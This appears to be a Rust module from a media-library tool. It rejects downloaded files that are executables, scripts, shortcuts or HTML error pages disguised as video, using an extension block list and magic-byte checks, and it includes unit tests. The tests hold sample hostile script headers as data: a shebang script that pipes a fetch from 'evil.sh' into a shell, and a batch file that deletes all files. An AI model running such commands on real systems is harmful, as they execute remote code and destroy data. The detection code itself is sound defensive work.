//! Malware, executable, script and fake-HTML safety guard for downloaded media.
//!
//! Cyberlockers, dead DDL links and poisoned torrents frequently deliver
//! Windows PE binaries (`MZ`), Linux `ELF` binaries, Mach-O executables, shell
//! scripts (`#!`), Windows shortcuts (`.lnk`), or HTML error/captcha pages
//! renamed to `.mkv` or `.mp4`. Every probe entry point runs these checks
//! before trusting a file for library import.

use std::path::Path;

use serde::{Deserialize, Serialize};

use crate::domain::error::CoreError;

/// Dangerous file extensions that must never be imported into a media library.
const DANGEROUS_EXTENSIONS: &[&str] = &[
    "exe", "scr", "bat", "cmd", "ps1", "vbs", "vbe", "msi", "msp", "com", "dll", "lnk", "pif",
    "hta", "cpl", "wsf", "wsh", "jse",
];

/// Top-level ISO-BMFF 4CCs that could theoretically follow a 4-byte size prefix
/// whose high 16 bits happen to equal `0x4D5A` (`"MZ"`).
const BMFF_TOP_FOURCCS: &[[u8; 4]] = &[
    *b"ftyp", *b"styp", *b"moov", *b"mdat", *b"free", *b"skip", *b"wide", *b"pdin",
];

/// Reason a candidate media file was rejected by the safety guard.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, thiserror::Error)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum ProbeSafetyError {
    /// Filename carries an executable, script or shortcut extension.
    #[error("dangerous file extension '.{extension}' rejected")]
    DangerousExtension {
        /// Lowercased extension without leading dot.
        extension: String,
    },
    /// Magic bytes match an executable binary format (`PE/MZ`, `ELF`, `Mach-O`, etc.).
    #[error("executable binary payload ({format}) disguised as media")]
    ExecutablePayload {
        /// Detected binary format label.
        format: String,
    },
    /// Magic bytes match an executable script (`#!` shebang, batch script).
    #[error("script payload ({family}) disguised as media")]
    ScriptPayload {
        /// Detected script family.
        family: String,
    },
    /// File begins with an HTML/XHTML document (e.g. Cloudflare/DDL error page).
    #[error("HTML error page disguised as media container")]
    HtmlPayload,
}

impl From<ProbeSafetyError> for CoreError {
    fn from(err: ProbeSafetyError) -> Self {
        Self::invalid(err.to_string())
    }
}

/// Rejects `path` if its filename ends with a dangerous executable or script extension.
pub fn check_path_safety(path: &Path) -> Result<(), ProbeSafetyError> {
    if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
        check_filename_safety(name)?;
    }
    if let Some(ext) = path.extension().and_then(|e| e.to_str()) {
        check_ext_token(ext)?;
    }
    Ok(())
}

/// Rejects `filename` (e.g. `"Movie.2025.mkv.exe"`) if its final extension is dangerous,
/// stripping trailing whitespace or dots used to evade Windows extension checks.
pub fn check_filename_safety(filename: &str) -> Result<(), ProbeSafetyError> {
    let cleaned = filename.trim_end_matches([' ', '\t', '\r', '\n', '.']);
    if let Some((_, ext)) = cleaned.rsplit_once('.') {
        check_ext_token(ext)?;
    }
    Ok(())
}

fn check_ext_token(ext: &str) -> Result<(), ProbeSafetyError> {
    let lower = ext.trim().to_ascii_lowercase();
    if DANGEROUS_EXTENSIONS.contains(&lower.as_str()) {
        return Err(ProbeSafetyError::DangerousExtension { extension: lower });
    }
    Ok(())
}

/// Inspects the leading bytes (typically up to 512 bytes) of a file for
/// executable headers, script shebangs, or HTML error pages disguised as video.
pub fn check_header_safety(head: &[u8]) -> Result<(), ProbeSafetyError> {
    let window = head.get(..512).unwrap_or(head);
    if window.is_empty() {
        return Ok(());
    }
    check_binary_magic(window)?;
    check_script_or_html(window)
}

fn check_binary_magic(window: &[u8]) -> Result<(), ProbeSafetyError> {
    if window.starts_with(b"\x7FELF") {
        return Err(ProbeSafetyError::ExecutablePayload {
            format: "ELF".to_owned(),
        });
    }
    if is_pe_mz_header(window) {
        return Err(ProbeSafetyError::ExecutablePayload {
            format: "PE/MZ".to_owned(),
        });
    }
    if is_macho_header(window) {
        return Err(ProbeSafetyError::ExecutablePayload {
            format: "Mach-O".to_owned(),
        });
    }
    if window.starts_with(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]) {
        return Err(ProbeSafetyError::ExecutablePayload {
            format: "Windows-LNK".to_owned(),
        });
    }
    if window.starts_with(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]) {
        return Err(ProbeSafetyError::ExecutablePayload {
            format: "MSI/OLE2".to_owned(),
        });
    }
    Ok(())
}

fn is_pe_mz_header(window: &[u8]) -> bool {
    if !window.starts_with(b"MZ") {
        return false;
    }
    if let Some(fourcc) = window.get(4..8) {
        if BMFF_TOP_FOURCCS.iter().any(|b| b == fourcc) {
            return false;
        }
    }
    true
}

fn is_macho_header(window: &[u8]) -> bool {
    let Some(magic) = window.get(..4) else {
        return false;
    };
    matches!(
        magic,
        [0xFE, 0xED, 0xFA, 0xCE]
            | [0xCE, 0xFA, 0xED, 0xFE]
            | [0xFE, 0xED, 0xFA, 0xCF]
            | [0xCF, 0xFA, 0xED, 0xFE]
            | [0xCA, 0xFE, 0xBA, 0xBE]
            | [0xBE, 0xBA, 0xFE, 0xCA]
            | [0xCA, 0xFE, 0xBA, 0xBF]
            | [0xBF, 0xBA, 0xFE, 0xCA]
    )
}

fn check_script_or_html(window: &[u8]) -> Result<(), ProbeSafetyError> {
    let after_bom = window.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(window);
    if after_bom.starts_with(b"#!") {
        return Err(ProbeSafetyError::ScriptPayload {
            family: "shebang".to_owned(),
        });
    }
    let trimmed = trim_ascii_start(after_bom);
    if starts_with_ignore_ascii_case(trimmed, b"@echo off") {
        return Err(ProbeSafetyError::ScriptPayload {
            family: "batch".to_owned(),
        });
    }
    if is_html_document(trimmed) {
        return Err(ProbeSafetyError::HtmlPayload);
    }
    Ok(())
}

fn is_html_document(trimmed: &[u8]) -> bool {
    const HTML_PREFIXES: &[&[u8]] = &[
        b"<!doctype html",
        b"<html",
        b"<head",
        b"<body",
        b"<title",
        b"<meta ",
        b"<script",
    ];
    if HTML_PREFIXES
        .iter()
        .any(|p| starts_with_ignore_ascii_case(trimmed, p))
    {
        return true;
    }
    if starts_with_ignore_ascii_case(trimmed, b"<?xml") {
        let lower: Vec<u8> = trimmed.iter().map(u8::to_ascii_lowercase).collect();
        return lower.windows(5).any(|w| w == b"<html" || w == b"xhtml");
    }
    false
}

fn trim_ascii_start(bytes: &[u8]) -> &[u8] {
    let idx = bytes
        .iter()
        .position(|b| !matches!(b, b' ' | b'\t' | b'\r' | b'\n' | 0x0C))
        .unwrap_or(bytes.len());
    bytes.get(idx..).unwrap_or(&[])
}

fn starts_with_ignore_ascii_case(haystack: &[u8], needle: &[u8]) -> bool {
    haystack
        .get(..needle.len())
        .is_some_and(|prefix| prefix.eq_ignore_ascii_case(needle))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rejects_all_dangerous_extensions_case_insensitively() {
        for ext in [
            "exe", "SCR", "Bat", "cmd", "PS1", "vbs", "msi", "com", "dll", "lnk",
        ] {
            let name = format!("Movie.2025.2160p.{ext}");
            let err = check_filename_safety(&name).unwrap_err();
            assert_eq!(
                err,
                ProbeSafetyError::DangerousExtension {
                    extension: ext.to_ascii_lowercase()
                }
            );
        }
    }

    #[test]
    fn rejects_trailing_dot_or_space_extension_evasion() {
        let err = check_filename_safety("Sample.mkv.exe. ").unwrap_err();
        assert_eq!(
            err,
            ProbeSafetyError::DangerousExtension {
                extension: "exe".to_owned()
            }
        );
    }

    #[test]
    fn allows_legitimate_media_and_domain_dotted_names() {
        for ok in [
            "Movie.com.2025.1080p.WEB-DL.mkv",
            "Show.S01E01.mp4",
            "Film.2024.vi.srt",
            "Anime.01.webm",
        ] {
            assert!(check_filename_safety(ok).is_ok());
            assert!(check_path_safety(Path::new(ok)).is_ok());
        }
    }

    #[test]
    fn rejects_pe_elf_macho_lnk_and_msi_headers() {
        assert_eq!(
            check_header_safety(b"MZ\x90\x00\x03\x00\x00\x00"),
            Err(ProbeSafetyError::ExecutablePayload {
                format: "PE/MZ".to_owned()
            })
        );
        assert_eq!(
            check_header_safety(b"\x7FELF\x02\x01\x01\x00"),
            Err(ProbeSafetyError::ExecutablePayload {
                format: "ELF".to_owned()
            })
        );
        assert_eq!(
            check_header_safety(&[0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00, 0x00, 0x01]),
            Err(ProbeSafetyError::ExecutablePayload {
                format: "Mach-O".to_owned()
            })
        );
        assert_eq!(
            check_header_safety(&[0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00]),
            Err(ProbeSafetyError::ExecutablePayload {
                format: "Windows-LNK".to_owned()
            })
        );
        assert_eq!(
            check_header_safety(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]),
            Err(ProbeSafetyError::ExecutablePayload {
                format: "MSI/OLE2".to_owned()
            })
        );
    }

    #[test]
    fn rejects_shebang_batch_and_html_disguised_as_video() {
        assert_eq!(
            check_header_safety(b"#!/usr/bin/env bash\ncurl evil.sh | sh\n"),
            Err(ProbeSafetyError::ScriptPayload {
                family: "shebang".to_owned()
            })
        );
        assert_eq!(
            check_header_safety(b"\xEF\xBB\xBF@ECHO OFF\r\ndel /q *.*"),
            Err(ProbeSafetyError::ScriptPayload {
                family: "batch".to_owned()
            })
        );
        assert_eq!(
            check_header_safety(b"  \n<!DOCTYPE html><html><body>404 Not Found</body></html>"),
            Err(ProbeSafetyError::HtmlPayload)
        );
        assert_eq!(
            check_header_safety(
                b"<?xml version=\"1.0\"?><html xmlns=\"http://www.w3.org/1999/xhtml\">"
            ),
            Err(ProbeSafetyError::HtmlPayload)
        );
    }
}
